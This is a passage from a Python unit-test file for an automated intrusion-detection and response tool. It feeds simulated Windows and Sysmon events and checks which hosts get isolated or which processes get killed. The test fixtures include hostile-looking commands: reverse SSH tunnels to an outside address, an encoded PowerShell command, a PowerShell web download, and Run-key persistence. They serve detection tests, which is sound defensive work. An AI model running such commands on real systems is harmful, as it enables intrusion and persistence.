        begin(22, "C:\\ProgramData\\two.exe", "C:\\Windows\\explorer.exe")
        k.pids[22] = "two.exe"
        self.assertEqual([o[:2] for o in d.options()[0][1]], [("isolate", ("SRV-FILE",)), ("kill_process", ("SRV-FILE", 22))])

    def test_an_installed_program_saving_its_own_files_is_not_ransomware(self):
        for image, count in (("C:\\Program Files\\CAD\\Design.exe", 0), (PS, 1)):
            d = defender({"options": [], "why": ""})
            for i in range(6):
                d.sysmon({"host": "pc-one", "event_id": 11, "image": image, "process_id": 5, "user": "ann", "timestamp": "2026-12-23T12:00:00Z",
                          "target_filename": "C:\\Users\\ann\\Documents\\part%d.iges" % i})
            self.assertEqual(len(d.ransom), count)

    def test_a_remote_desktop_from_a_held_machine_counts_fully(self):
        at = {"timestamp": "2026-12-23T12:00:00Z", "host": "dc-one"}
        for held, weight in ((False, 2), (True, 3)):
            d = defender({"options": [], "why": ""})
            d.old_logins.add(("boss", "10.0.0.1"))
            d.security(dict(at, event_id=4624, target_user="boss", logon_type=10, ip_address="10.0.0.1"))
            d.sysmon(dict(at, event_id=1, image=PS, parent_image="C:\\Windows\\explorer.exe", command_line="x", process_id=5, user="boss"))
            if held:
                d.done[("isolate", "PC1")] = 0
            d.decide()
            self.assertEqual(d.cases["DC01"].signs["desktop shell"][0], weight)

    def test_ordinary_administration_is_no_question(self):
        d, seen = defender(None), []
        d.ask = lambda text: seen.append(text) or {"options": [], "why": ""}
        at = {"timestamp": "2026-12-23T12:00:00Z", "host": "pc-two"}
        d.sysmon(dict(at, event_id=1, image=PS, parent_image="C:\\Windows\\System32\\wsmprovhost.exe", command_line="inventory.ps1", process_id=5, user="boss"))
        d.security(dict(at, event_id=4698, task_name="\\Inventory", command=PS, subject_user="boss"))
        d.decide()
        self.assertEqual(seen, [])

    def test_policy_written_over_the_network_never_stops_windows_itself(self):
        d = defender({"options": [], "why": ""})
        at = {"timestamp": "2026-12-23T12:00:00Z", "host": "dc-one"}
        d.security(dict(at, event_id=4624, target_user="stranger", logon_type=3, ip_address="10.0.0.1"))
        d.sysmon(dict(at, event_id=11, image="System", process_id=4, user="", target_filename="C:\\Windows\\SYSVOL\\corp\\Policies\\a\\run.ps1"))
        self.assertNotIn(4, d.cases["DC01"].pids)
        self.assertNotIn(4, d.cases["DC01"].implants)
        self.assertEqual(d.cases["PC1"].signs["source of attack"][0], 4)

    def test_tunnel_programs_are_a_sign_and_plain_ssh_is_not(self):
        at = {"timestamp": "2026-12-23T12:00:00Z", "host": "pc-two", "event_id": 1, "image": "C:\\Windows\\System32\\OpenSSH\\ssh.exe",
              "parent_image": "C:\\Windows\\System32\\cmd.exe", "process_id": 5, "user": "ann"}
        for cmd, sign in (("ssh -N -R 8443:10.0.0.10:3389 u@203.0.113.50", True), ("ssh -D 1080 u@203.0.113.50", True), ("code.exe tunnel --name x", True), ("ssh ann@web-one", False)):
            d = defender({"options": [], "why": ""})
            d.sysmon(dict(at, command_line=cmd))
            self.assertEqual("command" in d.case("pc-two").signs, sign, cmd)

    def test_a_first_remote_desktop_from_a_machine_counts_fully(self):
        d = defender({"options": [], "why": ""})
        at = {"timestamp": "2026-12-23T12:00:00Z", "host": "dc-one"}
        d.security(dict(at, event_id=4624, target_user="ann", logon_type=10, ip_address="10.0.0.1"))
        d.sysmon(dict(at, event_id=1, image=PS, parent_image="C:\\Windows\\explorer.exe", command_line="x", process_id=5, user="ann"))
        d.decide()
        self.assertEqual(d.cases["DC01"].signs["desktop shell"][0], 3)

    def test_the_windows_log_of_started_programs_is_read_too(self):
        d = defender({"options": [], "why": ""})
        line = {"timestamp": "2026-12-23T12:00:00Z", "host": "pc-two", "event_id": 4688, "new_process_name": PS, "new_process_id": 7,
                "parent_process_name": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "creator_process_id": 3, "command_line": "powershell dir", "subject_user": "svc"}
        d.security(line)
        k = d.case("pc-two")
        self.assertIn("strange shell", k.signs)
        first = k.seen[7] = 1.0
        d.security(line)                            # the same start again changes nothing
        self.assertEqual(k.seen[7], first)

    def test_windows_itself_is_never_offered_to_stop(self):
        d = defender({"options": [], "why": ""})
        k = d.case("dc-one")
        k.add("group policy", 3, "x")
        k.add("injection", 3, "x")
        k.pids.update({4: "system", 600: "lsass.exe", 700: "powershell.exe"})
        offered = {o[1][1] for _, opts in d.options() for o in opts if o[0] == "kill_process"}
        self.assertEqual(offered, {700})

    def test_a_script_tool_that_looks_up_an_outside_name_is_stopped_too(self):
        d = defender({"options": [1], "why": ""})
        ask = lambda h, image, answer: d.sysmon(dict(host=h, event_id=22, image=image, query_name="cdn.example.com", query_results=answer, process_id=77, timestamp="2026-11-12T01:00:00Z"))
        ask("pc-one", PS, "10.0.0.4")
        ask("pc-one", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "203.0.113.5")
        self.assertFalse([k for k in d.cases.values() if k.signs])
        ask("dc-one", PS, "203.0.113.5")
        self.assertIn(77, d.cases["DC01"].implants)

    def test_a_program_that_started_long_after_the_others_is_a_rare_sign(self):
        d = defender({"options": [1], "why": ""})
        d.hidden = {"PC1": [{"pid": 9000, "process": "svchost.exe", "remote_addr": "203.0.113.5", "remote_port": 443}]}
        d.decide()
        self.assertEqual([x for x in d.done], [("isolate", "PC1")])

    def test_without_names_the_file_server_is_the_one_everybody_uses(self):
        d = defender(None)
        d.hosts = {"S%d" % i: {"id": "S%d" % i, "hostname": "srv%d" % i, "role": "fileserver", "ip": "10.0.1.%d" % i} for i in (1, 2)}
        self.assertTrue(d.is_file_server("S1") and d.is_file_server("S2"))
        for i in range(9):
            d.traffic({"id.orig_h": "10.0.0.%d" % i, "id.resp_h": "10.0.1.2", "id.resp_p": 445})
        d.traffic({"id.orig_h": "10.0.0.1", "id.resp_h": "10.0.1.1", "id.resp_p": 445})
        self.assertEqual([d.is_file_server("S1"), d.is_file_server("S2")], [False, True])

    def test_the_companys_own_entry_with_the_same_name_stays(self):
        d = defender(None)
        page = {"autoruns": [{"artifact_id": "own", "name": "Upd", "command": "c:\\own.exe"}, {"artifact_id": "his", "name": "Upd", "command": "c:\\his.exe"}]}
        d.c.host, d.usual = lambda h: page, {("autoruns", "upd", "c:\\own.exe")}
        k = d.case("pc-one")
        k.entries.add("upd")
        self.assertEqual(d.artifacts("PC1", k), [("his", "Upd")])

    def test_an_ordinary_program_on_many_machines_is_no_sign_but_its_rare_address_is(self):
        svc = lambda i, ip: dict(out("m%d" % i, "C:\\Windows\\System32\\svchost.exe"), destination_ip=ip)
        d = defender(None)
        d.learned = False
        d.by_name = {"m%d" % i: "M%d" % i for i in range(20)}
        d.hosts = {h: {"id": h, "hostname": h.lower(), "role": "workstation"} for h in d.by_name.values()}
        lines = [svc(i, "203.0.113.%d" % a) for a in (5, 6) for i in range(20)] + [svc(3, "198.51.100.9")]
        for see in (d.meet, d.sysmon):                  # as in run(): first who goes where, then judge
            for r in lines:
                see(r)
        self.assertFalse([k for k in d.cases.values() if k.signs])
        d.learned, late = True, d.later
        for r in late:
            d.sysmon(r)
        self.assertEqual([h for h, k in d.cases.items() if "outside" in k.signs], ["M3"])

    def test_a_task_with_a_tool_others_use_too_is_everyday_work(self):
        def signs(command):
            d = defender(None)
            d.by_name = {"m%d" % i: "M%d" % i for i in range(5)}
            d.hosts = {h: {"id": h, "hostname": h.lower(), "role": "workstation"} for h in d.by_name.values()}
            line = lambda i, c: dict(host="m%d" % i, event_id=4698, subject_user="ann", task_name="\\T", command=c, timestamp="2026-11-12T01:00:00Z")
            lines = [line(i, "powershell.exe -File C:\\Scripts\\report.ps1") for i in range(4)] + [line(4, command)]
            for see in (d.meet, d.security):
                for r in lines:
                    see(r)
            d.decide()
            self.assertEqual(d.done, {})
            return set(d.cases["M4"].signs)
        self.assertEqual(signs("powershell.exe -File C:\\Scripts\\other.ps1"), {"ordinary task"})
        for his in ("C:\\ProgramData\\u.exe", "powershell.exe -File C:\\ProgramData\\u.ps1", "powershell.exe -enc aQBlAHgA", "powershell.exe iwr https://x.example/a"):
            self.assertEqual(signs(his), {"task"}, his)

    def test_script_entry_and_outside_contact_in_one_minute_are_a_break_in(self):
        def signs(second, value):
            d = defender(None)
            d.learned = False
            d.sysmon(dict(host="pc-one", event_id=1, image=PS, parent_image="C:\\Program Files\\Microsoft Office\\WINWORD.EXE", process_id=5, command_line="powershell Get-Date", timestamp="2026-11-12T01:00:00Z"))
            d.sysmon(dict(host="pc-one", event_id=13, image="C:\\Windows\\System32\\reg.exe", target_object="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Upd", details=value, process_id=6, timestamp="2026-11-12T01:00:02Z"))
            d.sysmon(dict(out("pc-one", "C:\\Windows\\System32\\svchost.exe"), timestamp=second))
            return set(d.cases["PC1"].signs)
        self.assertIn("break-in chain", signs("2026-11-12T01:00:03Z", "C:\\ProgramData\\U\\u.exe"))
        self.assertNotIn("break-in chain", signs("2026-11-12T01:30:00Z", "C:\\ProgramData\\U\\u.exe"))
        self.assertNotIn("break-in chain", signs("2026-11-12T01:00:03Z", "C:\\Program Files\\U\\u.exe"))

    def test_a_sign_on_many_machines_stops_counting(self):
        d = defender({"options": list(range(1, 60)), "why": ""})
        d.by_name = {"m%d" % i: "M%d" % i for i in range(9)}
        d.hosts = {h: {"id": h, "hostname": h.lower(), "role": "workstation"} for h in d.by_name.values()}
        for h in d.by_name:
            d.case(h).add("task", 2, "")
            d.case(h).add("outside", 2, "")
        d.decide()
        self.assertEqual(d.done, {})

    def test_an_entry_rolled_out_to_five_machines_is_ordinary(self):
        def kinds(machines):
            d = defender({"options": [], "why": ""})
            d.by_name = {"m%d" % i: "M%d" % i for i in range(9)}
            d.hosts = {h: {"id": h, "hostname": h.lower(), "role": "workstation"} for h in d.by_name.values()}
            rows = [dict(startup("m%d" % i), details="C:\\ProgramData\\Contoso\\agent.exe") for i in range(machines)]
            for r in rows:
                d.meet(r)
            for r in rows:
                d.sysmon(r)
            d.decide()
            return {n for k in d.cases.values() for n in k.signs}
        self.assertIn("startup", kinds(2))
        self.assertNotIn("startup", kinds(5))

    def test_a_doubting_haiku_does_not_stop_the_two_sure_signs(self):
        for sign, acts in (("strange shell", True), ("break-in chain", True), ("lsass dump", False)):
            d = defender({"options": [], "why": "not sure"})
            d.case("pc-one").add(sign, 3, "")
            d.decide()
            self.assertEqual(any(a[0] == "isolate" for a in d.done), acts, sign)

    def test_ordinary_signs_do_not_add_up_without_haiku(self):
        for signs, acts in (((("lsass", 1), ("office script", 1), ("task", 2)), False), ((("startup", 2), ("outside", 2)), True)):
            d = defender(None)
            for n, w in signs:
                d.case("pc-one").add(n, w, "")
            d.decide()
            self.assertEqual(any(x[0] == "isolate" for x in d.done), acts, signs)

    def test_an_ordinary_task_is_ordinary_before_the_normal_days_are_read(self):
        def kinds(command, learned):
            d = defender({"options": [], "why": ""})
            d.learned = learned
            r = dict(host="pc-one", event_id=4698, subject_user="CORP\\ann", task_name="\\Clean", command=command)
            d.meet(r)
            d.security(r)
            d.decide()
            return set(d.cases["PC1"].signs)
        self.assertEqual(kinds("C:\\Windows\\System32\\cleanmgr.exe /sagerun:1", False), {"ordinary task"})
        self.assertEqual(kinds("C:\\Windows\\System32\\cleanmgr.exe /sagerun:1", True), {"task"})
        self.assertEqual(kinds("powershell.exe -enc aQBlAHgA", False), {"task"})

    def test_two_sure_signs_need_no_answer_from_haiku(self):
        for sign, acts in (("strange shell", True), ("break-in chain", True), ("lsass dump", False)):
            d = defender(None)
            d.case("pc-one").add(sign, 3, "")
            d.decide()
            self.assertEqual(any(a[0] == "isolate" for a in d.done), acts, sign)

    def test_never_more_than_three_machines_at_once(self):
        d = defender({"options": list(range(1, 60)), "why": ""})
        d.by_name = {"m%d" % i: "M%d" % i for i in range(5)}
        d.hosts = {h: {"id": h, "hostname": h.lower(), "role": "workstation"} for h in d.by_name.values()}
        for h in d.by_name:
            d.case(h).add("startup", 2, "")
            d.case(h).add("outside", 2, "")
        d.decide()
        self.assertEqual(sum(a[0] == "isolate" for a in d.done), 3)

    def test_odd_answers_do_nothing(self):
        d = defender({"options": [99, "x", -3], "why": ""})
        for r in (out("pc-one", PS), startup("pc-one")):
            d.sysmon(r)
        d.decide()
        self.assertEqual(d.done, {})


if __name__ == "__main__":
    unittest.main()
